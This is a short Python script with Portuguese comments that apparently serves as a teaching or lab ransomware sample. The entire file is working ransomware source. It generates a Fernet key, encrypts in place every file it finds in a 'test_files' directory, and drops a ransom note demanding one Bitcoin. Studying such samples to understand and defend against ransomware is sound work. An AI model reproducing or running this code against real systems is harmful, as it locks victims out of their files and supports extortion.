from cryptography.fernet import Fernet
import os

#1 Gerar uma chave de criptografia e salvar

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)
        
#2 Carregar a chave de criptografia
def carregar_chave():
    return open("chave.key", "rb").read()   

#3 Criptografar arquivos
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)     
        
#4 Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
        return lista
    
#5 Mensagem de resgate
def mensagem_resgate():
    with open("LEIA-ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados! Para recuperá-los, envie 1 Bitcoin para o endereço XYZ e entre em contato com nós.")  
        f.write("\n\nAviso: Não tente remover o ransomware ou descriptografar os arquivos por conta própria, pois isso pode resultar na perda permanente de seus dados.")
        
#6 Execução principal
def main():
     gerar_chave()   
     chave = carregar_chave()
     arquivos = encontrar_arquivos("test_files")
     for arquivo in arquivos:
         criptografar_arquivo(arquivo, chave)
     mensagem_resgate()       
     print("Ransomware executado! Arquivos criptografados!")
     
if __name__ == "__main__":
    main()     
    